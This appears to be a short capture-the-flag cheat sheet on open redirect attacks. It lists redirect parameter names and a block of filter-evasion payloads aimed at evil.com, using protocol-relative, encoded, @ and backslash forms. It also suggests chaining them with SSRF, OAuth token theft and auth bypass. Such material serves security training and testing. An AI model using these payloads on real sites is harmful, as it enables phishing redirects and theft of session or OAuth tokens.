# Open Redirect Attack Guide

## Overview
Open redirect vulnerabilities allow attackers to redirect users to malicious sites by manipulating URL parameters. In CTF contexts, they can be chained with SSRF or used to bypass authentication.

## Attack Strategy

### Step 1: Find Redirect Parameters
Common parameter names:
- url=, redirect=, next=, return=, returnUrl=, goto=, dest=, destination=
- continue=, target=, redir=, redirect_uri=, callback=, forward=

### Step 2: Test Payloads
```
# Basic redirect
?redirect=https://evil.com
?url=//evil.com
?next=/\evil.com

# Protocol-relative
?redirect=//evil.com

# URL encoding
?redirect=https%3A%2F%2Fevil.com

# Double URL encoding
?redirect=https%253A%252F%252Fevil.com

# Using @ symbol
?redirect=https://target.com@evil.com

# Using backslash
?redirect=https://target.com\@evil.com

# Internal redirect to steal tokens
?redirect=/admin
```

### Step 3: Chain with Other Attacks
- SSRF: Redirect server-side requests to internal services
- OAuth bypass: Manipulate redirect_uri to steal tokens
- Auth bypass: Redirect to admin pages after login

## CTF Context
- Open redirects may be used to bypass SSRF filters
- Login forms with redirect parameters may expose session tokens
- Chain: login → redirect to /admin → access flag
